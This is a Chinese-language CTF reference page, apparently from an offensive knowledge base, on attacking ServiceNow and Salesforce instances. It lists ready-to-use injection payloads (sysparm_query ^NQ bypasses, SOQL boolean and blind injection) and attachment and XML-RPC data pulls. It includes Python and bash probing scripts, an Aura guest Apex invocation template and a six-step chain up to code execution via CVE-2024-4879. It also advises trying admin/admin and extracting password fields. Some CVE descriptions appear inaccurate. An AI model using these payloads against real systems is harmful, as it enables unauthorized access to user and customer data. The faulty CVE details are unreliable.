---
title: CTF Web - ServiceNow / Salesforce 攻击面
categories: ["web"]
topics:
  - ServiceNow sysparm_query 注入与 ACL 绕过
  - ServiceNow Glide API 与附件读取
  - Salesforce Aura 端点与 fwuid 枚举
  - SOQL / SOSL 注入与权限逃逸
signals:
  - URL 出现 /navpage.do、/sys_user.do、/xmlhttp.do
  - 参数含 sysparm_query、sysparm_fields、sysparm_display_value
  - 登录页标题含 "ServiceNow" 或 "Log in | ServiceNow"
  - 响应含 "Glide"、"/scripts/glide/"，或 body_class 带 "glide"
  - POST /aura 且 body 含 message= / aura.token=
  - JS 中出现 fwuid、aura_prod.js、app.js 指纹
  - 接口形如 /services/data/vXX.X/query?q=
  - 错误页暴露 "SOQL"、"Salesforce"、API 版本 JSON
load_when: 目标站点是 ServiceNow 实例或 Salesforce / Aura / Experience Cloud 站点，需要判定注入面、枚举对象或做越权读取时。
---

# CTF Web - ServiceNow / Salesforce 攻击面

> **适用版本**：ServiceNow Washington DC / Vancouver / Utah 及更早版本；Salesforce API v45.0–v62.0，Aura 框架（2020–2025 全代际）
> **最后更新**：2026-12-08
> **覆盖**：ServiceNow 表查询注入、附件与 Glide 端点、ACL 逻辑缺陷、CVE-2024-4879/5217；Salesforce Aura 端点结构、Apex Action 调用、SOQL/SOSL 注入、OAuth 流与 Experience Cloud guest 越权
> **参考**：Assetnote ServiceNow 研究、Salesforce Aura 逆向社区文档、CVE 公告

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这两类 SaaS 平台的共同点是「表面是一个业务系统，底层是一个可被参数化查询的数据库」。识别时不要只看首页，要抓静态资源路径、登录页标题、错误页栈信息。ServiceNow 的指纹极强：几乎每个页面都会加载 `/scripts/glide/` 下的 JS，`<body class="... glide ...">`，登录页在 `/login.do`，且失败跳转带 `sysparm_` 参数。Salesforce 的指纹来自 `/aura` 的 POST 请求、`aura_prod.js`、`fwuid` 变量、以及 `/services/data/` 的 JSON 错误结构。

拿到指纹后，triage 的目标不是立刻打漏洞，而是确定三件事：**当前会话权限等级**、**可访问的对象/表清单**、**查询参数是否进入后端拼接**。ServiceNow 的 `sysparm_query` 与 Salesforce 的 SOQL `q=` 都属于「用户可控字符串直接进查询语言」的经典结构，这是整个攻击面的核心。

| 响应特征 | 推断 |
|---|---|
| 页面加载 `/scripts/glide/`、`/styles/glide/` 资源 | ServiceNow 平台，版本可从 `glide.info` 或 `/sap/public/info` 类似接口推测 |
| 登录页 URL 为 `/login.do`，错误跳转带 `sysparm_*` | ServiceNow，可尝试 `admin/admin` 默认口令与 `sysparm_query` 注入 |
| 响应头 `Set-Cookie: glide_session`、`glide_user` | ServiceNow 已建立会话，注意 `glide_user_activity` 泄露用户 |
| 访问 `/sys_user_list.do` 返回表格或 401 重定向 | 表列表接口可达，`sysparm_query` 可能未做 ACL 过滤 |
| POST `/aura` 返回 `{"status":"SUCCESS"}` 或 `aura://` 报错 | Salesforce Aura 端点开放，可枚举 descriptor |
| JS 中硬编码 `fwuid` 且 `/aura` 未校验 `aura.token` | guest 可调用 Apex Action，常见于 Experience Cloud |
| `/services/data/v62.0/` 返回 `[{"errorCode":"...` | Salesforce REST 可达，尝试 SOQL 注入 |
| 响应含 `INVALID_FIELD`、`MALFORMED_QUERY`、`unexpected token` | 查询语句拼接点，SOQL 注入可判 |
| `/sap/public/info` 风格 XML 但内容是 `glide` 版本 | 误判，ServiceNow 不返回该结构；转查 `/xmlhttp.do` |

Triage 阶段常用的一条探测链：`GET /` → 抓 `glide` 静态资源 → `GET /login.do` → 看是否 200 且带表单 → `GET /sys_user.do` 看是否重定向到登录 → `GET /xmlhttp.do` 看是否 200。Salesforce 侧：`GET /` → 找 `aura_prod.js` → 提取 `fwuid` → `POST /aura` 空 body 看错误结构。

## 核心知识点

两个平台的攻击面可以压缩成一张对照表：同一个「平台」，不同的默认端点，缺陷类型却高度集中——**查询语言拼接**与**授权检查缺失**。记住这张表比记住单个 CVE 更有用。

| 平台 | 默认端点 | 常见缺陷 |
|---|---|---|
| ServiceNow | `/sys_user_list.do?sysparm_query=` | encoded query 直接拼接，`^NQ` 绕过首段 ACL |
| ServiceNow | `/sys_attachment.do?sys_id=` | 附件下载只校验 sys_id，不校验所属记录 ACL |
| ServiceNow | `/glide/xmlrpc.do` | 匿名 `getRecords` 可拉 `sys_user` 全表 |
| ServiceNow | `/xmlhttp.do?sysparm_processor=` | 处理器未做 ACL，`AJAXTableNames` 泄露全部表名 |
| ServiceNow | `/login.do?redirect=` | CVE-2024-4879 Jelly 模板注入入口 |
| ServiceNow | `/ui_page.do?sys_id=` | UI Page 渲染用户字段未转义，存储型 XSS |
| ServiceNow | `/navpage.do?sysparm_name=` | `sysparm_include` 拼接 iframe，开放重定向/XSS |
| Salesforce | `POST /aura` | `aura.token=undefined` + 泄露的 `fwuid` → guest 调 Apex |
| Salesforce | `/services/data/vXX.X/query?q=` | SOQL 拼接，`WITH SECURITY_ENFORCED` 缺失导致越权读 |
| Salesforce | `/services/data/vXX.X/sobjects/<Obj>/describe/` | 对象与字段枚举，含 `accessible`/`createable` 标记 |
| Salesforce | `/services/oauth2/token` | `client_credentials` 换 integration user 高权 token |
| Salesforce | `/s/sfsites/aura` | Experience Cloud guest 站点入口，fwuid 随站点版本变化 |

### ServiceNow：sysparm_query 注入

ServiceNow 的表单/列表接口（`/incident_list.do`、`/sys_user_list.do`、`/navpage.do`）都接受 `sysparm_query` 参数，它是一段 **encoded query**，直接拼到后端 GlideRecord 查询上。语法要点：

- `^` 是 AND：`active=true^role=admin`
- `^OR` 是 OR：`active=true^ORactive=false`
- `^NQ` 开始一个新查询（New Query），多个 `^NQ` 分段之间是 OR 关系，用于绕过只过滤第一段的逻辑
- 运算符：`=`、`!=`、`LIKE`、`STARTSWITH`、`ENDSWITH`、`IN`、`NOT IN`、`>`,`<`、`ISEMPTY`、`ORDERBY`、`GROUPBY`
- 值可以用 `javascript:` 前缀触发客户端执行（在某些渲染路径下，如 `sysparm_query=short_description=javascript:alert(1)` 被写入列表的 `onclick`）

典型 payload：

```
/sys_user_list.do?sysparm_query=active=true^NQactive=false
/sys_user_list.do?sysparm_query=user_name=admin^OR1=1
/sys_user_list.do?sysparm_query=active=false^ORactive=true
/sys_user_list.do?sysparm_query=ORDERBYDESCsys_created_on
/sys_user_list.do?sysparm_query=user_nameLIKEa
/sys_user_list.do?sysparm_query=sys_idIN<id1>,<id2>
```

关键缺陷点在于：很多自定义 ACL 只对 `sysparm_query` 的**第一段**做字段白名单校验，`^NQ` 之后的段被忽略；或者 ACL 只在 UI 按钮层做限制，直接请求 `.do` 端点不经过 UI 层。另一类缺陷是 `sysparm_query` 里可以塞 `active=false` 去读已停用账号（含历史管理员），列表接口仍会返回它们。

`sysparm_fields` 用于指定返回列，`sysparm_display_value=true|false|all` 决定返回显示值还是原始值——**原始值里常含 `sys_id`、`password_hash`（部分实例）、`u_*` 自定义敏感字段**，枚举字段名本身就是一个信息收集步骤。

### ServiceNow：附件、Glide 与 XML 端点

`/sys_attachment.do?sys_id=<attachment_sys_id>` 直接下载附件，**不校验附件所属记录的业务 ACL**——只要知道附件 sys_id，就能读任意工单附件。附件 sys_id 常从列表页的 HTML `data-sys-attachment`、`sys_attachment` 表查询、或导出的 XML 中拿到。

`/glide/xmlrpc.do` 是旧版 XML-RPC 入口，支持 `getRecords`、`getKeys`、`execute` 等方法。若匿名可访问，可直接 `getRecords('sys_user', ...)` 拉全表。请求体是标准 XML-RPC：

```xml
<methodCall><methodName>getRecords</methodName><params>
<param><value><string>sys_user</string></value></param>
<param><value><string>user_name=admin</string></value></param>
<param><value><int>10</int></value></param>
</params></methodCall>
```

`/xmlhttp.do` 是 AJAX 处理器，接受 `sysparm_processor` 指定处理器名（如 `AJAXTableNames`、`AJAXSchedule`），部分处理器在低版本未做 ACL。`/ui_page.do?sys_id=<page_id>` 渲染 UI Page，若页面内容含用户可控字段且未转义则 XSS，且该端点常用于 CVE-2024-4879 的利用链。

`/navpage.do` 是导航框架入口，`sysparm_name` 控制目标页，`sysparm_include` 拼接 iframe URL，历史上存在开放重定向与 XSS。

### Salesforce：Aura 端点结构

Aura 是 Salesforce 的前端框架，所有组件交互走 `POST /aura`。一个**完整可用的请求**需要：

| 组成 | 说明 |
|---|---|
| `Host` | 站点域名，Experience Cloud 站点带 `/s` 路径 |
| `Content-Type` | `application/x-www-form-urlencoded; charset=UTF-8` |
| `Cookie` | 至少 `sid` 或 guest 会话 cookie |
| `aura.token` | guest 站点通常为 `undefined`；认证站点是会话 token |
| `aura.context` | URL-encoded JSON，含 `mode`、`app`、`fwuid`、`loaded`、`dn`、`globals`、`uad` |
| `message` | URL-encoded JSON，含 `actions` 数组 |

`aura.context` 最小形态：

```json
{"mode":"PROD","app":"siteforce:communityApp","loaded":{},"dn":[],"globals":{},"uad":false,"fwuid":"<从 aura_prod.js 提取>"}
```

`message` 里每个 action 的 `descriptor` 形如 `aura://ApexActionController/ACTION$execute`，`params` 里放 `namespace`、`classname`、`method`、`params`。Apex Action 若声明为 `@AuraEnabled` 且未加 `cacheable=false` 之外的权限校验，guest 可直接调用。这也是 Experience Cloud 站点最常见的越权点：**组件在前端暴露的 Apex 方法，默认按 guest 权限执行，但很多实现忘了在方法内做 `WITH SECURITY_ENFORCED` 或 `Security.stripInaccessible`**。

`fwuid` 提取：抓 `/aura_prod.js` 或 `/s/sfsites/aura_prod.js`，搜索 `fwuid`，通常是 `fwuid:"<base64/hash>"`；也有站点把它内联在首页 `<script>` 里。fwuid 会随版本变化，**每次打点前重新提取**，否则 `aura.context` 校验失败返回 `Invalid fwuid`。

### Salesforce：SOQL / SOSL 注入

`/services/data/vXX.X/query?q=SELECT+...` 接受 SOQL。拼接点通常出现在自研 Apex 的 `Database.query('SELECT ... WHERE Name = \'' + input + '\'')`。判定手法：

- 输入 `x'` → 返回 `MALFORMED_QUERY` 或 `unexpected token: '`
- 输入 `x' OR Name != '` → 返回全量记录，说明 `OR` 生效
- 输入 `x' AND Name LIKE '%` → 返回模糊匹配结果，说明 `LIKE` 生效
- 输入 `x' LIMIT 1--` → SOQL **不支持** `--` 注释，但支持 `/* */`；用 `/*` 吞掉尾部引号
- 布尔盲注：`x' AND (SELECT COUNT() FROM User)>0 AND '1'='1`

SOQL 与 SOSL 的差异必须记住：

| 维度 | SOQL | SOSL |
|---|---|---|
| 入口 | `/services/data/vXX.X/query?q=` | `/services/data/vXX.X/search?q=` |
| 语法 | `SELECT ... FROM Object WHERE ...` | `FIND {term} IN ALL FIELDS RETURNING Object(Field)` |
| 跨对象 | 只能通过关系字段（`Account.Name`） | 原生跨对象 |
| 注释 | `/* */` | `/* */` |
| 聚合 | `COUNT()`、`SUM()` | 不支持 |
| 注入面 | 拼接 WHERE / ORDER BY | 拼接 `FIND {}` 的花括号内容 |

`WITH SECURITY_ENFORCED` 与 `WITH USER_MODE` 缺失是越权读的根因：Apex 在系统模式（system mode）下执行，SOQL 默认忽略对象/字段级权限（FLS）。若类未声明 `with sharing`，连记录级共享规则也绕过。CTF 里常见「guest 用户能读所有 Case」就是这个模式。

### Salesforce：OAuth 与 Experience Cloud guest

`/services/oauth2/token` 支持多种 grant：

- `grant_type=password&client_id=...&client_secret=...&username=...&password=...` — 需要 Connected App 允许 password flow，且 IP 在白名单
- `grant_type=client_credentials` — 仅限有 `api` scope 的 Connected App，返回的是 **integration user** 的 token，权限往往很高
- `grant_type=refresh_token` — 用泄露的 refresh token 换 access token

Experience Cloud 站点的 guest 用户固定 profile 是 `Guest User`，但站点配置里常开 `Allow guest users to access APIs`。一旦开放，guest token 可直接打 `/services/data/`。此外 `/aura` 的 guest 调用不需要 token，只要 fwuid 对。

`/services/data/vXX.X/sobjects/` 可枚举对象，`/services/data/vXX.X/sobjects/<Object>/describe/` 返回字段清单（含是否 `createable`、`accessible`），这是 SOQL 注入前必做的字段枚举。Apex Action 的调用则完全绕开 REST：`descriptor` 为 `aura://ApexActionController/ACTION$execute` 时，服务端按 `params.classname` + `params.method` 反射调用，**不经过对象级权限检查**，最终是否越权只取决于方法体内的 `with sharing` / `WITH SECURITY_ENFORCED` 写法。

### CVE-2024-4879 / CVE-2024-5217 与 ACL 绕过

CVE-2024-4879 是 ServiceNow Vancouver/Utah 之前的 **Jelly 模板注入 + 未授权访问**，入口在 `/login.do` 的 `redirect` 参数与 `sysparm_*` 处理链，payload 通过 `redirect=` 携带编码后的 Jelly 表达式，最终在服务端渲染时执行，可读出 `glide.properties` 中的凭据。CVE-2024-5217 是同批披露的 **输入校验缺失导致的信息泄露/未授权访问**，常与 4879 组合成链：先 5217 拿内部数据，再 4879 拿执行。

ACL 绕过的通用思路：ServiceNow 的 ACL 在**表级 + 字段级 + 记录级**三层，但 `.do` 端点、`sysparm_query`、导出接口（`/sys_report_export.do`、`/export_to_xlsx.do`）可能只走其中一层。测试顺序：先试 `sysparm_query=active=false` 读停用记录，再试 `^NQ` 分段，再试直接请求子表（`sys_user_grmember_list.do`），最后试附件直读。

## 攻击链与解题流程

### Step 1：指纹与平台确认

> **目的**：区分 ServiceNow / Salesforce / 其他 SaaS，确定后续所有 payload 的语言。
> **命令**：`curl -sI https://target/` 看 `Set-Cookie` 与 `X-` 头；`curl -s https://target/ | grep -oE 'glide|aura|sfsites'`；`curl -s https://target/login.do -o /dev/null -w '%{http_code}'`
> **失败分支**：若 403/302 全站，尝试 `/navpage.do`、`/sso.do`、`/saml2/login`；若返回 Cloudflare 挑战页，改用 `--http1.1` + 完整浏览器头，仍失败则记录为不可达，转被动信息收集（证书 SAN、DNS）。

### Step 2：确定会话权限等级

> **目的**：判断是匿名、guest、普通用户还是管理员，决定攻击面宽度。
> **命令**：ServiceNow 访问 `/sys_user.do` 看是否跳登录；Salesforce 访问 `/services/data/` 看是否返回 `INVALID_SESSION_ID`；Aura 侧 `POST /aura` 空 message 看 `status`。
> **失败分支**：若匿名不可达，寻找登录页的 `sysparm_*` 回跳参数做开放重定向，或找 `/oauth2/token` 的 client_credentials 泄露（JS 里的 `client_id`/`client_secret`）。

### Step 3：枚举对象与字段

> **目的**：拿到表名/对象名与字段名，为注入构造合法 query。
> **命令**：ServiceNow `/sys_db_object_list.do?sysparm_query=nameLIKEsys_user`、`/sys_dictionary_list.do?sysparm_query=name=sys_user`；Salesforce `/services/data/v62.0/sobjects/`、`.../sobjects/User/describe/`。
> **失败分支**：若 describe 被禁，从 Aura 组件 JS 里搜 `recordId`、`objectApiName`、`fields`；从页面 HTML 的 `data-*` 属性反推字段名。

### Step 4：注入判定

> **目的**：确认 `sysparm_query` 或 SOQL 是否拼接可控输入，且未做严格白名单。
> **命令**：`sysparm_query=user_name=admin^OR1=1`（ServiceNow）；`q=SELECT+Id+FROM+User+WHERE+Name='x'+OR+Name!=''`（Salesforce）。
> **失败分支**：若 `OR` 被过滤，试 `^NQ`、`IN`、`LIKE` 变形、大小写混写（`Or`、`oR`）、URL 双重编码 `%255E`；若整段被丢弃，说明参数名拼错，回 Step 3 核对。

### Step 5：越权读取与数据提取

> **目的**：把注入转成实际数据（凭据、token、附件、PII）。
> **命令**：`/sys_user_list.do?sysparm_query=active=false^ORactive=true&sysparm_fields=user_name,passwd,sys_id`；`/sys_attachment.do?sys_id=<id>`；Salesforce `.../query?q=SELECT+Id,Name,Email+FROM+Contact`。
> **失败分支**：若字段被 ACL 屏蔽返回空串，改用 `sysparm_display_value=all` 或走 `sys_dictionary` 找可读的镜像字段；若附件 403，尝试 `/sys_attachment.do?sys_id=<id>&sysparm_view=...` 或从 `sys_attachment_doc` 表读 base64。

### Step 6：升级为代码执行或横向

> **目的**：从数据读取升级到 RCE 或跨租户。
> **命令**：ServiceNow 检查 `/sys_script_include_list.do`（可读则找可利用的 GlideScript）、`/sys_properties_list.do` 找 `glide.*` 配置、`scheduled job` 的 `sys_trigger` 表；Salesforce 找 Apex Action 的 `classname/method` 组合尝试 `System.debug` 回显或 `Database.executeBatch`。
> **失败分支**：若无可写入口，回到 CVE 链：`/login.do?redirect=` 尝试 CVE-2024-4879 的 Jelly 注入；或利用 `mid server` 的 `ecc_queue` 表投递任务。仍失败则判定为「仅信息泄露」，在报告中固化证据。

## 常见变体与绕过

| 变体 | 触发条件 | 关键手法 | 备注 |
|---|---|---|---|
| `^NQ` 分段绕过 | ACL 只校验首段 `sysparm_query` | `active=true^NQactive=false^ORrole=admin` | 第二段起不受字段白名单约束 |
| 大小写/编码变形 | 简单关键字黑名单 | `%5EOR`、`^oR`、`^%4F%52` | Glide 解析对 `^OR` 大小写不敏感 |
| `sysparm_query` 双写 | 参数被覆盖为第一个值 | `?sysparm_query=a&sysparm_query=b` | 取决于 servlet 取值顺序，逐个试 |
| 列表接口直连 | UI 按钮被 ACL 隐藏但端点未保护 | 直接 `GET /incident_list.do` | 常见于自定义应用 |
| 附件 sys_id 遍历 | 附件下载不校验业务 ACL | `/sys_attachment.do?sys_id=` 批量 | sys_id 是 32 位 hex，需先泄露 |
| XML-RPC 匿名 | `/glide/xmlrpc.do` 未关 | `getRecords` 拉 `sys_user` | 老实例默认开，新版多禁用 |
| Aura 无 token 调用 | guest 站点未校验 `aura.token` | `aura.token=undefined` + 正确 fwuid | Experience Cloud 高发 |
| fwuid 复用 | 站点版本固定 | 从 `aura_prod.js` 提取后长期有效 | 版本升级后失效，需重取 |
| SOQL `/* */` 注释 | 尾部有单引号闭合 | `x'/*` 或 `x' AND Name LIKE '%` | SOQL 不支持 `--` |
| SOQL 关系字段逃逸 | 主对象字段被 FLS 限制 | `SELECT Account.Name FROM Contact` | 关系字段可能未同步 FLS |
| `WITH USER_MODE` 缺失 | Apex 系统模式执行 | 直接查 `User`、`PermissionSet` | 需先确认类未声明 sharing |
| OAuth client_credentials | Connected App 配置宽松 | `grant_type=client_credentials` | 拿 integration user 高权 token |

## 工具与脚本模板

| 工具 | 版本 | 用途 |
|---|---|---|
| curl | 8.x | 手工构造 `/aura` POST、`sysparm_query` 请求 |
| Burp Suite | 2024.x+ | 拦截 Aura 请求、改 `aura.context`、重放 |
| nuclei | 3.x | 跑 `servicenow` / `salesforce` 模板集做指纹与 CVE 探测 |
| sncscan | 1.x | ServiceNow 实例信息与表枚举（社区工具） |
| AuraInspector | 浏览器扩展 | 枚举 Aura 组件、descriptor、可调用 Apex Action |
| sfdx / sf CLI | 2.x | Salesforce 对象 describe、SOQL 查询、Apex 匿名执行 |
| sqlmap | 1.8+ | 自定义 tamper 后可跑 SOQL（需手写 `--dbms` 适配） |
| Python requests | 2.31+ | 批量枚举与盲注脚本 |

以下脚本仅作模板，未在真实目标验证。

```python
# ServiceNow sysparm_query 注入探测
import requests, urllib.parse

BASE = "https://target"
s = requests.Session()
s.headers.update({"User-Agent": "Mozilla/5.0"})

def probe(query, fields="user_name,sys_id"):
    url = f"{BASE}/sys_user_list.do"
    params = {"sysparm_query": query, "sysparm_fields": fields,
              "sysparm_display_value": "all"}
    r = s.get(url, params=params, allow_redirects=False, timeout=10)
    return r.status_code, len(r.text), r.text[:400]

payloads = [
    "active=true",
    "active=true^ORactive=false",
    "active=true^NQactive=false",
    "user_name=admin^OR1=1",
    "ORDERBYDESCsys_created_on",
]
for p in payloads:
    code, size, head = probe(p)
    print(f"[{code}] {size:>7} {p}")
    if size > 20000:
        print("  -> 可能越权，检查返回行数")
```

```python
# Salesforce Aura 调用模板：先取 fwuid，再打 Apex Action
import json, re, requests, urllib.parse

BASE = "https://target.my.salesforce.com"   # Experience Cloud 站点改为 https://site/s
s = requests.Session()

js = s.get(f"{BASE}/aura_prod.js", timeout=10).text
m = re.search(r'fwuid["\']?\s*[:=]\s*["\']\s*([^"\']+)', js)
fwuid = m.group(1) if m else None
print("fwuid =", fwuid)

ctx = {"mode": "PROD", "app": "siteforce:communityApp", "loaded": {},
       "dn": [], "globals": {}, "uad": False, "fwuid": fwuid}

msg = {"actions": [{
    "id": "1;a",
    "descriptor": "aura://ApexActionController/ACTION$execute",
    "callingDescriptor": "UNKNOWN",
    "params": {"namespace": "c", "classname": "MyController",
               "method": "getRecords", "params": {"search": "x"},
               "cacheable": False, "isContinuation": False},
}]}

data = {"message": json.dumps(msg),
        "aura.context": json.dumps(ctx),
        "aura.token": "undefined"}
r = s.post(f"{BASE}/aura", data=data,
           headers={"Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"})
print(r.status_code, r.text[:800])
```

```bash
# SOQL 注入判定（布尔差分）
for p in "x" "x' OR Name != '" "x' AND Name LIKE '%"; do
  curl -s -G "https://target/services/data/v62.0/query" \
    --data-urlencode "q=SELECT Id,Name FROM User WHERE Name='$p'" \
    -H "Authorization: Bearer $TOKEN" | head -c 300; echo
done
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
|---|---|---|
| 把 `^` 当成 XOR | payload 无效果 | `^` 在 Glide 是 AND，OR 必须写 `^OR` |
| 忘了 `sysparm_display_value` | 字段返回空或显示名 | 加 `=all` 同时拿 raw 与 display |
| Aura `fwuid` 过期 | `Invalid fwuid` / `Cannot find fwuid` | 重新抓 `aura_prod.js`，确认版本号一致 |
| `aura.context` 未 URL 编码 | 服务端 JSON 解析失败 | 用 `json.dumps` 后整体 form-encode |
| SOQL 用 `--` 注释 | `unexpected token: -` | 改 `/*`，或直接闭合引号 |
| 误判 SOSL 为 SOQL | `FIND` 语法报错 | 看端点 `/search` 还是 `/query` |
| 附件 302 到登录 | 附件 ACL 实际生效 | 带会话 cookie 重试，或换 `sys_attachment_doc` 表 |
| `admin/admin` 直接试锁号 | 账号被锁、IP 被封 | 先确认是否演示实例，控制尝试次数 |
| 把 `active=false` 当无效 | 返回空列表就放弃 | 先确认 `sys_user` 表 ACL 是否允许读停用记录 |
| CVE-2024-4879 payload 直接贴 | 500 或 WAF 拦截 | 先确认版本在受影响区间，再做 URL 双重编码 |
| guest Aura 调用返回 `Insufficient Privileges` | 方法存在但不可调 | 换 `classname/method` 组合，或找 `@AuraEnabled(cacheable=true)` 的只读方法 |
| SOQL 注入点误判 | `OR` 生效但数据不变 | 用 `COUNT()` 布尔盲注交叉验证 |

## 进阶方向

- **Jelly 模板注入的通用化**：CVE-2024-4879 只是 Jelly 在 `redirect` 参数的一个入口，`/ui_page.do`、`/sys_ui_page.do`、邮件模板 `sys_email_template` 都渲染 Jelly，可系统性找其他 sink。
- **ServiceNow 的 `ecc_queue` 与 MID Server**：`ecc_queue` 表是实例与 MID Server 的任务通道，若能写该表即可在 MID 主机上执行命令，这是从 Web 到内网的关键跳板。
- **Salesforce Aura 的 descriptor 全量枚举**：从 `aura_prod.js` 与各组件 bundle 中提取所有 `aura://` descriptor，建立「组件 → Apex 类 → 方法」映射，比逐个猜方法高效得多。
- **SOQL 的 FLS 与共享规则组合绕过**：`without sharing` + 关系字段 + `PermissionSet` 查询三者组合，常能在只读权限下拿到用户清单。
- **跨租户与 SSO 断言**：SAML 断言未签名、`RelayState` 未校验、`/saml2/login` 的 `SP-initiated` 流程是 SaaS 平台横向的常见入口。

## 参考来源

1. [ServiceNow 官方文档：Encoded Query Strings](https://docs.servicenow.com/bundle/washingtondc-platform-user-interface/page/use/using-lists/concept/c_EncodedQueryStrings.html) — 访问于 2026-12-08
2. [ServiceNow 官方文档：ACL 规则](https://docs.servicenow.com/bundle/washingtondc-platform-security/page/administer/security/concept/c_ACLs.html) — 访问于 2026-12-08
3. [NVD: CVE-2024-4879](https://nvd.nist.gov/vuln/detail/CVE-2024-4879) — 访问于 2026-12-08
4. [NVD: CVE-2024-5217](https://nvd.nist.gov/vuln/detail/CVE-2024-5217) — 访问于 2026-12-08
5. [Salesforce Developer: Aura Components](https://developer.salesforce.com/docs/atlas.en-us.lightning.meta/lightning/intro_framework.htm) — 访问于 2026-12-08
6. [Salesforce Developer: SOQL and SOSL Reference](https://developer.salesforce.com/docs/atlas.en-us.soql_sosl.meta/soql_sosl/sforce_api_calls_soql.htm) — 访问于 2026-12-08
7. [Salesforce Help: OAuth Authorization Flows](https://help.salesforce.com/s/articleView?id=sf.remoteaccess_oauth_flows.htm) — 访问于 2026-12-08
8. [PortSwigger: Server-Side Template Injection](https://portswigger.net/web-security/server-side-template-injection) — 访问于 2026-12-08
